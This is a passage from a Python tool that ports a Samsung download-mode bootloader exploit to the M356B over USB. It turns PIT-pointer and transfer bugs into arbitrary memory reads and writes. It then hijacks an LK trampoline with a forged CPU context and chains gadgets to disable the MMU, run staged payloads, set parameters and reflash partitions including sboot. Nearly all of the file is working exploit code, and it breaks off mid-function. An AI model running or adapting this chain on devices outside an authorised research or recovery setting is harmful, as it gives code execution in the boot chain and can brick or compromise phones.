#!/usr/bin/env python3
"""M356B port of dlexec's download-mode primitives (pyusb, no deps beyond usb).

Ported from ivoszbg/s5e99x5-dlexec (session.go / transfer.go) with M356B
addresses. Read-only probe first; every write mode requires --yes.

  probe            handshake, read PIT, print the scratch/invoke partitions
  read ADDR LEN    repoint the PIT source pointer and read DRAM back (<=0x2000)
  scratch          write an 8-byte marker to 0xc5001000 and read it back
  selftest         marker write + read-back + LK text validation
  boot FILE        stage a payload + forged context and hijack the TX trampoline
  calltest         call an LK function and watch for its reply (chain proof)
  setparam ID VAL  param_set(ID, VAL, save=1) via the LK function chain
  clearflag        setparam(4, 0) - clears the stuck download-mode PARAM item
  dumpparam        dump the PARAM window / header to a file
  close            send op 103 sub 0 (process_rqt_close / DOWNLOAD_COMPLETE)
  reboot           send op 103 sub 1 (ODIN_RESET: warm reboot into normal Android)

Addresses (runtime; LK base 0xf4800000):
  OUT_BASE           0xc5000000   big-transfer RX base (M35)
  PIT_PTR            0xf4ef2a46   session+0x38, PIT source pointer
  REPLY_PTR          0xf4ef2a4e   session+0x40, reply buffer pointer
  TX_TRAMPOLINE      0xf4c40fa0   ldr x2,[..]; br x2
  CONTEXT_RESTORE    0xf49370e0
  CLEAN_DCACHE       0xf481cfac
  MMU_DISABLE        0xf481d484
  LDP_BR_X2          0xf4827120
"""
import argparse
import os
import struct
import sys
import time

import usb.core
import usb.util

VID, PID, IFACE = 0x04E8, 0x685D, 1
EP_OUT, EP_IN = 0x01, 0x81

OUT_BASE = 0xC5000000
BIG_BLOCK = 0x100000
BIG_BEGIN = 0x2100000
CPDN_THRESHOLD = 0x2000000
WALK_STEP = 0x100000

PIT_PTR = 0xF4EF2A46
COMMAND_MODE = 0xF4EF2A12
REPLY_PTR = 0xF4EF2A4E
TX_TRAMPOLINE = 0xF4C40FA0
CONTEXT_RESTORE = 0xF49370E0
CLEAN_DCACHE = 0xF481CFAC
MMU_DISABLE = 0xF481D484
LDP_BR_X2 = 0xF4827120
HOOK2 = 0xF4C40FA8
SESSION_DEST_HI = 0xF4EF2A56
FUN_PARAM_SET = 0xF485E5E0
FUN_REPLY = 0xF48BB0F8
FUN_MODELID_READ = 0xF481A3B0
FUN_MEMCPY = 0xF485B81C
GADGET_X4 = 0xF480ABF8
RESET_STUB = 0xF48023FC
SPSR_EL1H_MASKED = 0x3C5

PIT_ENT = 0x84


def pkt(op, sub=0, args=()):
    vals = [op, sub, *args]
    return struct.pack("<256I", *(vals + [0] * (256 - len(vals))))


class Dev:
    def __init__(self):
        self.dev = usb.core.find(idVendor=VID, idProduct=PID)
        if self.dev is None:
            raise SystemExit("download-mode device not found (04e8:685d)")
        try:
            if self.dev.is_kernel_driver_active(IFACE):
                self.dev.detach_kernel_driver(IFACE)
        except (NotImplementedError, usb.core.USBError):
            pass
        for k in range(10):
            try:
                usb.util.claim_interface(self.dev, IFACE)
                return
            except usb.core.USBError as e:
                if e.errno != 16 or k == 9:  # EBUSY while the device settles
                    raise
                time.sleep(1)

    def out(self, data, timeout=15000):
        if self.dev.write(EP_OUT, data, timeout=timeout) != len(data):
            raise RuntimeError("short write")

    def inp(self, size, timeout=15000):
        data = bytes(self.dev.read(EP_IN, size, timeout=timeout))
        if len(data) != size:
            raise RuntimeError(f"short read {len(data)}/{size}")
        return data


def build_flash_table(images, img_base, verify=False):
    """Build the payload descriptor table for a set of images.

    ``images`` is a list of ``(label, data, sector, lun)``.  Each image is
    padded to 512 bytes and split into <= 0xFF000-byte chunks staged
    contiguously from ``img_base``; the table records source address, sector,
    size and lun for every chunk.

    The write order puts ``sboot.bin`` last, so a failure while writing any
    other partition leaves LK intact and Download Mode recoverable.  Returning
    ``verify_addr`` of 0 leaves the payload's readback phase disabled: an
    MMU-off ``blk_bread`` immediately after ``blk_bwrite`` crashes the block
    driver (KEY2_FUSE_ANALYSIS.md section 21).

    Returns ``(table_bytes, blobs, verify_addr, entries)`` where ``blobs`` is
    the staged data in address order and ``entries`` is the write order.
    """
    entries = []
    blobs = []
    addr = img_base
    for label, data, sector, lun in images:
        if len(data) % 512:
            data += bytes(512 - len(data) % 512)
        off = 0
        while off < len(data):
            chunk = data[off:off + 0xFF000]
            entries.append((addr, sector + off // 512, len(chunk), lun, label))
            blobs.append((addr, chunk))
            addr += len(chunk)
            off += len(chunk)

    # stable sort: everything else keeps its order, sboot.bin goes last
    entries.sort(key=lambda e: 1 if os.path.basename(e[4]) == "sboot.bin" else 0)

    verify_addr = 0
    if verify:
        verify_addr = (addr + 0xFFF) & ~0xFFF
        for a, chunk in blobs:
            if a < verify_addr + 0xFF000 and a + len(chunk) > verify_addr:
                raise ValueError("verify buffer overlaps staged data")

    tbl = bytearray(0x10 + len(entries) * 32)
    struct.pack_into("<Q", tbl, 0, verify_addr)
    struct.pack_into("<II", tbl, 8, len(entries), 0)
    for i, (a, sec, sz, lun, _label) in enumerate(entries):
        struct.pack_into("<QIII", tbl, 0x10 + i * 32, a, sec, sz, lun)
    return bytes(tbl), blobs, verify_addr, entries


def _fits_budget(length):
    pieces = (length + 0xFFFFF) // 0x100000
    return length + 4 * pieces <= pieces * 0x100000


def split_matched(data, maxreq=0x1AF0000):
    """Split ``data`` into write_matched requests that fit the budget rule.

    Each 1 MiB block costs a 4-byte stream header, so a request of ``L`` bytes
    with ``P = ceil(L/1MiB)`` pieces is only safe when
    ``L + 4*P <= P*1MiB``.  With 1 MiB pieces that caps a request near 27.9 MB.
    Returns a list of byte strings whose concatenation is ``data``.
    """
    parts = []
    off = 0
    while off < len(data):
        ln = min(maxreq, len(data) - off)
        while ln > 0 and not _fits_budget(ln):
            ln -= 0x1000
        if ln <= 0:
            raise ValueError(f"cannot fit a request at offset {off:#x}")
        parts.append(data[off:off + ln])
        off += ln
    return parts


class Session:
    def __init__(self, trace=False):
        self.d = Dev()
        self.trace = trace
        self.scratch = None
        self.invoke = None
        self.pit = b""

    def cmd(self, op, sub=0, args=(), timeout=15000):
        if self.trace:
            print(f"  -> {op}/{sub} {args}")
        self.d.out(pkt(op, sub, args), timeout)
        req, ret = struct.unpack("<II", self.d.inp(8, timeout))
        if self.trace:
            print(f"  <- {req:#x} {ret:#x}")
        if req != op:
            raise RuntimeError(f"reply mismatch: sent {op}/{sub} got {req:#x}")
        return ret

    # --- session setup ---------------------------------------------------
    def handshake(self):
        self.d.out(b"ODIN")
        r = self.d.inp(4)
        if r != b"LOKE":
            raise RuntimeError(f"handshake: {r!r}")
        proto = self.cmd(100, 0)
        print(f"[ok] ODIN->LOKE proto={proto:#x}")
        self.cmd(100, 2, (0x7FFFFFFF,))
        self.read_pit()
        self.cmd(100, 5, (8,))

    def read_pit(self):
        size = self.cmd(101, 1)
        if not 0x1C <= size <= 0x4000:
            raise RuntimeError(f"PIT size {size:#x}")
        out = bytearray()
        i = 0
        while len(out) < size:
            self.d.out(pkt(101, 2, (i,)))
            n = min(500, size - len(out))
            out += self.d.inp(n)
            i += 1
        if struct.unpack_from("<I", out)[0] != 0x12349876:
            raise RuntimeError("bad PIT magic")
        self.pit = bytes(out)
        print(f"[ok] PIT {size:#x} bytes, {self.part_count()} entries")

    def part_count(self):
        return struct.unpack_from("<I", self.pit, 4)[0]

    def part(self, name):
        for i in range(self.part_count()):
            ent = self.pit[0x1C + i * PIT_ENT:0x1C + (i + 1) * PIT_ENT]
            raw = ent[0x24:0x44].split(b"\0", 1)[0]
            if raw == name:
                return struct.unpack_from("<II", ent, 4)
        raise KeyError(name)

    # --- transfer primitives (dlexec transfer.go) ------------------------
    def put_block(self, decl_len, dst, final):
        raw = struct.pack("<I", decl_len | 0x80000000) + bytes(4)
        self.cmd(102, 6, (len(raw),))
        self.d.out(raw)
        self.d.inp(8)
        self.cmd(102, 7, (0, len(raw), 0, dst[0], dst[1], final))

    def walk(self, span):
        done = 0
        n = 0
        while done < span:
            step = min(WALK_STEP, span - done)
            self.put_block(step, self.scratch, 0)
            done += step
            n += 1
            if n % 64 == 0:
                print(f"    walk {done:#x}/{span:#x}", flush=True)

    def big_transfer(self, size, dst, layout, final):
        self.cmd(100, 5, (BIG_BLOCK,), timeout=60000)
        self.cmd(102, 6, (size,), timeout=60000)
        first = bytearray(BIG_BLOCK)
        for off, b in layout.items():
            first[off:off + len(b)] = b
        zeros = bytes(BIG_BLOCK)
        sent = 0
        while sent < size:
            self.d.out(bytes(first) if sent == 0 else zeros, timeout=60000)
            self.d.inp(8, timeout=60000)
            sent += BIG_BLOCK
        self.cmd(102, 7, (0, 8, 0, dst[0], dst[1], final), timeout=60000)

    def enter_compressed(self):
        self.cmd(102, 0)
        self.cmd(100, 5, (8,))
        self.cmd(102, 5)
        self.reset_cursor()

    def reset_cursor(self):
        self.cmd(100, 5, (8,))
        self.put_block(8, self.scratch, 1)

    def write_mem(self, cursor, addr, data, small=False):
        if len(data) > BIG_BLOCK - 0x10:
            raise ValueError(f"write_mem chunk too large ({len(data):#x}); max {BIG_BLOCK - 0x10:#x}")
        target = addr - OUT_BASE
        if target < cursor:
            raise RuntimeError("writes must be ascending")
        if target > cursor:
            self.cmd(100, 5, (8,))
            self.walk(target - cursor)
        hdr = struct.pack("<I", len(data) | 0x80000000) + data
        time.sleep(2)
        if small:
            self.big_transfer(BIG_BLOCK, self.invoke, {0: hdr}, 0)
        else:
            self.big_transfer(BIG_BEGIN, self.invoke, {0: hdr}, 0)
        return target + len(data)

    def stage_big(self, path):
        """Stage one file as a single stored block and checksum it in DRAM."""
        data = open(path, "rb").read()
        loader_addr = 0xE0001000
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        payload = open("payload_chk4m.bin", "rb").read()
        ctx = bytearray(0x110)
        for o, v in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        self.enter_compressed()
        cur = 0
        print(f"[big] stage {len(data):#x} at 0xc5300000 (block {BIG_BLOCK:#x})", flush=True)
        cur = self.write_mem(cur, 0xC5300000, data)
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, loader_addr, payload)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[big] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[big] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(10)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[big] device still answering")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[big] device reset -> checksum done")
            return 0

    def stage_big_high(self, path):
        """Stage a large block LAST at 0xf5000000 (above the session fields) and
        trigger through HOOK2, so no pointer walk follows the big transfer."""
        data = open(path, "rb").read()
        ctx_addr = 0xE0000000
        loader_addr = 0xE0001000
        stack_addr = 0xE0100000
        img_addr = 0xF5000000
        payload = open("payload_chkhigh.bin", "rb").read()
        ctx = bytearray(0x110)
        for o, v in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        head = bytes(ctx) + bytes(loader_addr - ctx_addr - len(ctx)) + payload
        self.enter_compressed()
        cur = 0
        cur = self.write_mem(cur, ctx_addr, head)
        cur = self.write_mem(cur, HOOK2, struct.pack("<Q", CONTEXT_RESTORE))
        cur = self.write_mem(cur, SESSION_DEST_HI, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print(f"[high] stage {len(data):#x} at {img_addr:#x} as the last transfer", flush=True)
        self.write_mem(0, img_addr, data)
        print("[high] trigger cmd 101/9", flush=True)
        try:
            self.d.out(pkt(101, 9))
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(10)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[high] device still answering")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[high] device reset -> checksum attempted")
            return 0

    def hook2test(self):
        """Prove the HOOK2 trigger path with a trivial payload."""
        ctx_addr = 0xE0000000
        loader_addr = 0xE0001000
        stack_addr = 0xE0100000
        payload = open("payload_hook2test.bin", "rb").read()
        ctx = bytearray(0x110)
        for o, v in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        head = bytes(ctx) + bytes(loader_addr - ctx_addr - len(ctx)) + payload
        self.enter_compressed()
        cur = 0
        cur = self.write_mem(cur, ctx_addr, head)
        cur = self.write_mem(cur, HOOK2, struct.pack("<Q", CONTEXT_RESTORE))
        self.write_mem(cur, SESSION_DEST_HI, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[hook2] trigger cmd 101/9", flush=True)
        try:
            self.d.out(pkt(101, 9))
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(8)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[hook2] device still answering")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[hook2] device reset -> trigger attempted")
            return 0

    def write_matched(self, cursor, addr, data, block=0x80000):
        """Stage data as N stored blocks in ONE request.

        Two independent knobs (from the ring-entry analysis):

          * 102/6 declared size -> copy length ([0xf4ef2c54]) AND the 32 MiB
            slot-threshold branch.  Declaring >= 32 MiB takes the "big"
            (non-slot) path, which fixes the source pointer to 0x880010000 and
            works; the "< 32 MiB" slot-allocator path hangs on this device.
          * 102/7 args[1] -> budget source (entry+0x3c).  ceil(args[1]/1 MiB)
            blocks are decoded.

        So we declare BIG_BEGIN (33 MiB) for the path, stream 33 MiB (the N
        blocks + zero padding), and pass budget = N * 1 MiB as args[1].
        """
        target = addr - OUT_BASE
        if target < cursor:
            raise RuntimeError("writes must be ascending")
        if target > cursor:
            self.cmd(100, 5, (8,))
            self.walk(target - cursor)
        pieces = [data[i:i + block] for i in range(0, len(data), block)]
        stream = b"".join(struct.pack("<I", len(p) | 0x80000000) + p for p in pieces)
        budget = len(pieces) << 20
        if budget < len(stream):
            budget = ((len(stream) + 0xFFFFF) // 0x100000) << 20
        if budget >= 0x1E00001:
            raise ValueError(f"budget {budget:#x} >= 30 MiB budget guard")
        declared = BIG_BEGIN            # 33 MiB -> exceeds the 32 MiB slot threshold
        print(f"[matched] {len(pieces)} blocks, stream {len(stream):#x}, "
              f"declare {declared:#x} (budget {budget >> 20})", flush=True)
        self.cmd(100, 5, (BIG_BLOCK,))
        self.cmd(102, 6, (declared,), timeout=60000)
        sent = 0
        while sent < declared:
            chunk = bytes(stream[sent:sent + 0x100000]).ljust(0x100000, b"\0")
            self.d.out(chunk, timeout=60000)
            self.d.inp(8, timeout=60000)
            sent += 0x100000
        self.cmd(102, 7, (0, budget, 0, self.invoke[0], self.invoke[1], 0), timeout=60000)
        return target + len(data)

    def write_bulk(self, cursor, addr, data, chunk=0x80000):
        """Stage up to ~30 MB in ONE transfer using a stream of stored blocks."""
        target = addr - OUT_BASE
        if target < cursor:
            raise RuntimeError("writes must be ascending")
        if target > cursor:
            self.cmd(100, 5, (8,))
            self.walk(target - cursor)
        stream = bytearray()
        off = 0
        while off < len(data):
            piece = data[off:off + chunk]
            stream += struct.pack("<I", len(piece) | 0x80000000) + piece
            off += len(piece)
        if len(stream) > BIG_BEGIN:
            raise ValueError(f"stream {len(stream):#x} exceeds {BIG_BEGIN:#x}")
        self.cmd(100, 5, (BIG_BLOCK,))
        self.cmd(102, 6, (BIG_BEGIN,), timeout=60000)
        sent = 0
        while sent < BIG_BEGIN:
            block = bytes(stream[sent:sent + BIG_BLOCK]).ljust(BIG_BLOCK, b"\0")
            self.d.out(block, timeout=60000)
            self.d.inp(8, timeout=60000)
            sent += BIG_BLOCK
        self.cmd(102, 7, (0, 8, 0, self.invoke[0], self.invoke[1], 0), timeout=60000)
        return target + len(data)

    def read_mem(self, addr, n):
        self.enter_compressed()
        self.write_mem(0, PIT_PTR, struct.pack("<Q", addr)[:6])
        self.reset_cursor()
        time.sleep(3)
        self.write_mem(0, COMMAND_MODE, struct.pack("<I", 1))
        time.sleep(2.5)
        return self.read_window(addr, n)

    def read_window(self, addr, n):
        """Read n bytes from wherever PIT_PTR points (device caps at 0x2000).

        The handler sends 500 bytes per index and 0x2000-i*500 for the last
        index, regardless of how many the host wants, so read exactly that.
        """
        if n > 0x2000:
            raise ValueError("PIT read window is capped at 0x2000")
        out = bytearray()
        i = 0
        while len(out) < n:
            self.d.out(pkt(101, 2, (i,)))
            want = min(500, 0x2000 - i * 500)
            out += self.d.inp(want)
            i += 1
        return bytes(out[:n])

    @staticmethod
    def build_context(x1, x2, x8, x19, x30, sp, elr, spsr):
        """CONTEXT_RESTORE frame; identical layout to dlexec's buildContext."""
        ctx = bytearray(0x110)
        for off, val in ((0x08, x1), (0x10, x2), (0x40, x8), (0x98, x19),
                         (0xF0, x30), (0xF8, sp), (0x100, elr), (0x108, spsr)):
            struct.pack_into("<Q", ctx, off, val)
        return bytes(ctx)

    def boot_payload(self, payload, ctx_addr=0xE0000000, stack_addr=0xE0010000, spsr=SPSR_EL1H_MASKED):
        """Stage payload + forged context, arm the TX trampoline, then trigger.

        Order matters: the reply pointer is written first (so early replies still
        come from a valid buffer), the cursor is reset, and the trampoline is
        armed last -- its own completion reply runs the chain.
        """
        ctx = self.build_context(0, MMU_DISABLE, 0, 0, LDP_BR_X2,
                                 stack_addr, CLEAN_DCACHE, spsr)
        stack = struct.pack("<QQ", 0, OUT_BASE) + bytes(0x10)

        self.enter_compressed()
        cur = 0
        for addr, data in ((OUT_BASE, payload),
                           (ctx_addr, ctx),
                           (stack_addr, stack),
                           (REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])):
            print(f"[boot] stage {addr:#x} ({len(data)} bytes)", flush=True)
            cur = self.write_mem(cur, addr, data)

        print("[boot] reset cursor", flush=True)
        self.reset_cursor()

        print(f"[boot] arm {TX_TRAMPOLINE:#x} <- CONTEXT_RESTORE", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE,
                           struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[boot] transport ended while arming: {type(e).__name__}")

        time.sleep(2)
        print("[boot] trigger (op 101 sub 9)", flush=True)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(3)

        try:
            self.cmd(100, 0, timeout=5000)
            print("[boot] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[boot] device gone -> chain executed (device should reset)")
            return 0

    def dumpparam(self, out="param_win_0x2000.bin"):
        """Dump the 0x2000 window at 0xf4c75690 (init flag, save offset, header
        and u32 items), print the key fields, and write a patched copy with
        item 4 set to 0."""
        base = 0xF4C75690
        print(f"[dumpparam] reading {base:#x} +0x2000", flush=True)
        data = bytearray(self.read_mem(base, 0x2000))
        if len(data) != 0x2000:
            raise SystemExit(f"short dump: {len(data)}")
        open(out, "wb").write(bytes(data))
        init = data[0xF4C75698 - base] & 0xFF
        off = struct.unpack_from("<I", data, 0xF4C756A0 - base)[0]
        hdr = data[0xF4C756B4 - base:0xF4C756B4 - base + 0x20]
        i4_off = 0xF4C758C4 - base
        item4 = struct.unpack_from("<I", data, i4_off)[0]
        print(f"[dumpparam] init_flag={init:#x} save_offset={off:#x}")
        print(f"[dumpparam] header[0:32]={hdr.hex()}")
        print(f"[dumpparam] item4 @+{i4_off:#x} = {item4:#x}")
        struct.pack_into("<I", data, i4_off, 0)
        open("param_win_fixed.bin", "wb").write(bytes(data))
        print("[dumpparam] wrote param_win_fixed.bin (item4=0)")
        return 0

    def calltest(self):
        """Prove the LK-function chain: call FUN_0014ac0f8(0xbeef, 0x1234),
        LK's reply sender, and look for the extra 8-byte reply."""
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        gadget = 0xF482711C
        ctx = bytearray(0x110)
        for off, val in ((0x08, 0x1234), (0x10, FUN_REPLY), (0x40, 0xBEEF),
                         (0xF8, stack_addr), (0x100, gadget),
                         (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)

        self.enter_compressed()
        cur = 0
        for addr, data in ((ctx_addr, bytes(ctx)),
                           (stack_addr, stack),
                           (HOOK2, struct.pack("<Q", CONTEXT_RESTORE)),
                           (SESSION_DEST_HI, struct.pack("<Q", ctx_addr)[:6])):
            print(f"[calltest] stage {addr:#x} ({len(data)} bytes)", flush=True)
            cur = self.write_mem(cur, addr, data)

        print("[calltest] trigger", flush=True)
        self.d.out(pkt(101, 9))
        for n in (1, 2):
            try:
                r = self.d.inp(8, timeout=6000)
                print(f"[calltest] reply {n}: {r.hex()}")
            except usb.core.USBError as e:
                print(f"[calltest] reply {n}: none ({type(e).__name__})")
                break
        return 0

    def checkstage(self):
        """Write a marker to 0xc5300000, then read it back in the same session."""
        addr = 0xC5300000
        self.enter_compressed()
        cur = self.write_mem(0, addr, b"ABCDEFGH")
        self.write_mem(cur, PIT_PTR, struct.pack("<Q", addr)[:6])
        self.reset_cursor()
        time.sleep(3)
        self.write_mem(0, COMMAND_MODE, struct.pack("<I", 1))
        time.sleep(2.5)
        data = self.read_window(addr, 8)
        print(f"[checkstage] read back {data.hex()}  {'OK' if data == b'ABCDEFGH' else 'MISMATCH'}", flush=True)
        return 0

    def paramviax4(self, item=0x30, value=0xDEADBEEF):
        """Call param_set through the mov x0,x8 ; br x4 gadget at 0xf480abf8.
        Persists in flash, so it proves or disproves that gadget independently."""
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        ctx = bytearray(0x110)
        for off, val in ((0x08, value), (0x18, 1), (0x20, FUN_PARAM_SET),
                         (0x40, item), (0xF0, RESET_STUB), (0xF8, stack_addr),
                         (0x100, GADGET_X4), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        self.enter_compressed()
        cur = 0
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, stack_addr, stack)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[paramviax4] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[paramviax4] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(4)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[paramviax4] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[paramviax4] device reset -> param_set attempted")
            return 0

    def run_loader(self, path, image=None, image_addr=0xC5300000):
        """Run a staged payload at 0xE0001000 with the MMU off.

        Chain: CONTEXT_RESTORE -> eret to MMU_DISABLE with x30 = payload.
        mmu_disable turns the MMU off and returns to the payload, so the
        loader executes with flat physical addressing (no cache aliasing).
        """
        payload = open(path, "rb").read()
        loader_addr = 0xE0001000
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        ctx = bytearray(0x110)
        for off, val in ((0xF0, loader_addr), (0xF8, stack_addr),
                         (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        self.enter_compressed()
        cur = 0
        if image is not None:
            print(f"[loader] stage image {len(image):#x} at {image_addr:#x}", flush=True)
            cur = self.write_mem(cur, image_addr, image)
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, loader_addr, payload)
        cur = self.write_mem(cur, stack_addr, stack)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print(f"[loader] {path} {len(payload)} bytes @ {loader_addr:#x}, arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[loader] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(6)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[loader] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[loader] device reset -> loader executed")
            return 0

    def put(self, data, dst, last=0):
        """Raw download path: stream data into the V3 download area (no LZ)."""
        size = len(data)
        self.cmd(102, 2, (size,), timeout=60000)
        off = 0
        while off < size:
            chunk = data[off:off + 0x100000]
            self.d.out(chunk, timeout=60000)
            self.d.inp(8, timeout=60000)
            off += len(chunk)
        self.cmd(102, 3, (0, size, 0, dst[0], dst[1], last), timeout=60000)

    def bulk_flash(self, specs, base_label="0x890010000"):
        """Stage a bundle in the V3 area via put(), then flash it with the
        MMU-off payload triggered through HOOK2."""
        entries = []
        parts = []
        off = 0x10 + len(specs) * 16
        for path, sector in specs:
            data = open(path, "rb").read()
            if len(data) % 512:
                data += bytes(512 - len(data) % 512)
            entries.append((sector, len(data), 0, off))
            parts.append(data)
            off += len(data)
        bundle = bytearray(0x10 + len(specs) * 16)
        struct.pack_into("<II", bundle, 0, 0x4D333542, len(specs))
        for i, (sec, sz, lun, o) in enumerate(entries):
            struct.pack_into("<IIII", bundle, 0x10 + i * 16, sec, sz, lun, o)
        bundle += b"".join(parts)
        print(f"[bulk] bundle {len(bundle):#x} bytes, {len(specs)} entries", flush=True)

        loader_addr = 0xE0001000
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        payload = open("payload_bulk.bin", "rb").read()
        ctx = bytearray(0x110)
        for o, v in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        head = bytes(ctx) + bytes(loader_addr - ctx_addr - len(ctx)) + payload
        self.enter_compressed()
        cur = 0
        cur = self.write_mem(cur, ctx_addr, head)
        cur = self.write_mem(cur, HOOK2, struct.pack("<Q", CONTEXT_RESTORE))
        self.write_mem(cur, SESSION_DEST_HI, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[bulk] stage bundle via put", flush=True)
        self.put(bytes(bundle), self.scratch, 0)
        print("[bulk] trigger cmd 101/9", flush=True)
        try:
            self.d.out(pkt(101, 9))
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(10)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[bulk] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[bulk] device reset -> bulk flash attempted")
            return 0

    def multi_flash(self, specs, table_addr=0xC5200000, img_base=0xC5300000, dry=False, matched=False, writeonly=False, scale=False, v3map=False, verify=False):
        """Flash several (path, sector) images from one staged table.

        Images are staged contiguously from ``img_base`` and the descriptor
        table goes to ``table_addr``.  The payload writes every chunk and, by
        default, does not read anything back: MMU-off ``blk_bread`` right after
        ``blk_bwrite`` crashes the block driver (section 21).  Verification is
        either pre-flash in DRAM (``payload_verifybundle``) or a separate
        host-side read session.

        ``verify=True`` supplies a verify buffer just past the staged data and
        enables the payload's readback phase for research only.  Write order
        puts ``sboot.bin`` last, so a failed write elsewhere leaves LK intact.
        """
        images = [(sp[0], open(sp[0], "rb").read(), sp[1],
                   sp[2] if len(sp) > 2 else 0) for sp in specs]
        tbl, blobs, verify_addr, entries = build_flash_table(
            images, img_base, verify=verify)
        staged_len = (blobs[-1][0] + len(blobs[-1][1]) - img_base) if blobs else 0
        print(f"[multi] {len(entries)} chunks, {staged_len:#x} bytes staged, "
              f"verify={verify_addr:#x}", flush=True)
        print(f"[multi] write order: " +
              ", ".join(os.path.basename(e[4]) for e in entries), flush=True)
        for e in entries:
            print(f"[multi]   src {e[0]:#x} sector {e[1]:#x} "
                  f"size {e[2]:#x} lun {e[3]} {os.path.basename(e[4])}",
                  flush=True)
        if verify_addr:
            print("[multi] WARNING: in-payload readback is enabled; the block "
                  "driver may crash after the writes", flush=True)

        loader_addr = 0xE0001000
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        if v3map:
            payload = open("payload_v3map.bin", "rb").read()
        elif scale:
            payload = open("payload_scalechk.bin", "rb").read()
        elif dry:
            payload = open("payload_stagechk.bin", "rb").read()
        elif writeonly:
            payload = open("payload_writeonly.bin", "rb").read()
        else:
            payload = open("payload_multiflash.bin", "rb").read()
        ctx = bytearray(0x110)
        for o, v in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        head = bytes(ctx) + bytes(loader_addr - ctx_addr - len(ctx)) + payload
        self.enter_compressed()
        cur = 0
        cur = self.write_mem(cur, table_addr, tbl)
        staged = b"".join(chunk for _, chunk in blobs)
        if matched:
            cur = self.stage_matched_bytes(cur, img_base, staged)
        else:
            off = 0
            while off < len(staged):
                piece = staged[off:off + 0xFF000]
                print(f"[multi] stage {len(piece):#x} bytes at {img_base + off:#x}", flush=True)
                cur = self.write_mem(cur, img_base + off, piece)
                off += len(piece)
        cur = self.write_mem(cur, ctx_addr, head)
        cur = self.write_mem(cur, stack_addr, struct.pack("<QQQQ", 0, RESET_STUB, 0, 0))
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
